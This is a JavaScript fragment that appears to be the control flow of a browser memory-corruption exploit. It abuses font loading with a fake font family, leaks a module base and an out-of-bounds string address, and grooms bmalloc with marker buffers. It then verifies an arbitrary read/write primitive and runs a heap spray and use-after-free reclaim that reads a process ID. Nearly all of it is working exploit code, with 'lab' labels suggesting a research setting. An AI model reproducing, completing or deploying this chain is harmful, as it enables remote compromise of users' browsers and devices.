//#region Trigger
function checkTrigger() {
  const family = 'galberik_2_0_fake_font_trigger';
  const before = thenGetterCalls();
  const face = addFamily(family, null);
  installThenGetter(() => {});
  try {
    measure(family, 10);
  } finally {
    restoreThenGetter();
    removeFace(face);
  }
  const getterCalls = thenGetterCalls() - before;
  if (!(getterCalls > 0)) fail('Unable to trigger font loading', { getterCalls });
}
//#endregion
//#region Flow
async function autoCalibrate() {
  const runtime = {
    keysInGetter: TUNING.keysInGetter,
    spray: TUNING.spray,
    finalSpray: TUNING.finalSpray,
    chunk: null,
    oobBase: null,
    moduleBase: null,
    requestAddr: null,
  };
  checkTrigger();
  runStageLeak(runtime);
  stageOob(runtime);
  if (runtime.oobBase === null) fail('Unable to derive OOB base');
  leakModuleBase(runtime);
  logger.info(`Module base: ${toHex(runtime.moduleBase)}`);

  // Allocate marker Uint8Array backings before the OOB string is dropped so
  // they land near the write-round accessors in bmalloc; we will later
  // retarget the hit string's StringImpl to oobBase (ptr_A) and scan from JS.
  const markers = [];
  const markerMap = new Map();
  for (let i = 0; i < 256; i += 1) {
    const a = new Uint8Array(0x1000);
    const mv = 0x534d414c00000000n + BigInt(i);
    new DataView(a.buffer, a.byteOffset, a.byteLength).setBigUint64(0, mv, true);
    markers.push(a);
    markerMap.set(mv, { kind: 'small', idx: i, buf: a });
  }
  for (let i = 0; i < 4; i += 1) {
    const a = new Uint8Array(0x10000);
    const mv = 0x4249473100000000n + BigInt(i);
    new DataView(a.buffer, a.byteOffset, a.byteLength).setBigUint64(0, mv, true);
    markers.push(a);
    markerMap.set(mv, { kind: 'big1', idx: i, buf: a });
  }
  for (let i = 0; i < 2; i += 1) {
    const a = new Uint8Array(0x20000);
    const mv = 0x4249473200000000n + BigInt(i);
    new DataView(a.buffer, a.byteOffset, a.byteLength).setBigUint64(0, mv, true);
    markers.push(a);
    markerMap.set(mv, { kind: 'big2', idx: i, buf: a });
  }
  globalThis.__labBuffers = { markers, markerMap };
  logger.info(`[LAB] oobBase=${toHex(runtime.oobBase)} chunk=${toHex(runtime.chunk)} markers=${markers.length} gc=${typeof globalThis.gc}`);

  // Groom-free ARW integration test (pre-dropStringRefs, no gcPressure yet).
  // Verifies the reusable arw.js primitive works on the live Kraken/Galberik
  // runtime OOB string before the final-round GC and fake Font/Cairo stage,
  // then lets the normal chain continue to runFinalRound/runDirectActions.
  let gfArwOk = 0;
  const gfLog = (m) => { if (typeof gfArwLog === 'function') gfArwLog(m); else logger.info(m); };
  if (typeof gfArwAttach === 'function') try {
    const arw = gfArwAttach(runtime);
    globalThis.__gfArw = arw;
    const hdr = gfArwReadBytes(arw, arw.chunk, 20);
    const h0 = readU64(hdr, 0);
    const h8 = readU64(hdr, 8);
    const hlen = (h0 >> 32n) & 0xffffffffn;
    const hflags = readU32(hdr, 16);
    const hdrOk = (h8 === arw.chunk && hlen === 0x10ffffn && hflags === arw.origFlags) ? 1 : 0;
    gfLog(`[GF] attach chunk=${toHex(arw.chunk)} moduleBase=${toHex(arw.moduleBase)} oobBase=${toHex(arw.oobBase)} header=${hdrOk} h8=0x${h8.toString(16)} len=0x${hlen.toString(16)} flags=0x${hflags.toString(16)} writes=${arw.writes} retargets=${arw.retargets}`);
    const scratch = arw.chunk + 0x300n;
    const val = 0x1122334455667788n;
    gfArwWrite64(arw, scratch, val);
    const got = gfArwRead64(arw, scratch);
    const cycOk = got === val ? 1 : 0;
    const hdr2 = gfArwReadBytes(arw, arw.chunk, 20);
    const h0b = readU64(hdr2, 0);
    const h8b = readU64(hdr2, 8);
    const hlenb = (h0b >> 32n) & 0xffffffffn;
    const hflagsb = readU32(hdr2, 16);
    const hdr2Ok = (h8b === arw.chunk && hlenb === 0x10ffffn && hflagsb === arw.origFlags) ? 1 : 0;
    gfArwOk = (hdrOk && cycOk && hdr2Ok) ? 1 : 0;
    gfLog(`[GF] write64 addr=${toHex(scratch)} want=0x${val.toString(16)} got=0x${got.toString(16)} ok=${cycOk} headerAfter=${hdr2Ok} writes=${arw.writes} retargets=${arw.retargets}`);
    gfLog(`[GF] ARW_DONE ok=${gfArwOk} header=${hdrOk} cycle=${cycOk} headerAfter=${hdr2Ok} writes=${arw.writes} retargets=${arw.retargets}`);
  } catch (error) {
    gfLog(`[GF] ARW_ERR ${String((error && (error.stack || error.message)) || error).slice(0, 300)} writes=${globalThis.__gfArw ? globalThis.__gfArw.writes : -1}`);
  }

  const layout = activeLayout();
  const requestAddr = BigInt(runtime.chunk) + BigInt(layout.dataDelta) + BigInt(layout.inlineRequestOffset);
  if (requestAddr <= 0n) fail('Unable to resolve request address: ' + toHex(requestAddr));
  runtime.requestAddr = requestAddr;
  if (!runtime.moduleBase) fail('Unable to locate module base');
  dropStringRefs();
  await gcPressure();
  const spray = stageFinalSpray(runtime);
  if (spray.length !== runtime.finalSpray || !spray.every((item) => item.length === layout.chars)) {
    fail('Unable to prepare final spray', { expected: runtime.finalSpray });
  }
  const family = 'galberik_2_0_fake_font_final';
  const result = runFinalRound(runtime, family);
  if (!result.ok) fail('Unable to reclaim final round', result.diag ?? null);
  let processId = null;
  let hitIndex = -1;
  for (let i = 0; i < spray.length; i += 1) {
    let value = 0n;
    for (let j = 7; j >= 0; j -= 1) {
      value = (value << 8n) | BigInt(spray[i].charCodeAt(layout.objects.r1 + j) & 0xff);
    }
    if (value !== 0n) {
      processId = value;
      hitIndex = i;
      break;
    }
  }
  logger.info(`Process ID: ${processId ?? 'unknown'}`);
  logger.info(`Notification sent: ${NOTIFY_TEXT}`);
  const retained = { runtime, layout, spray, tableSpray: result.spray || [], family, face: result.face || null, hitIndex };
  globalThis.__labState = retained;
  return retained;
}
//#endregion
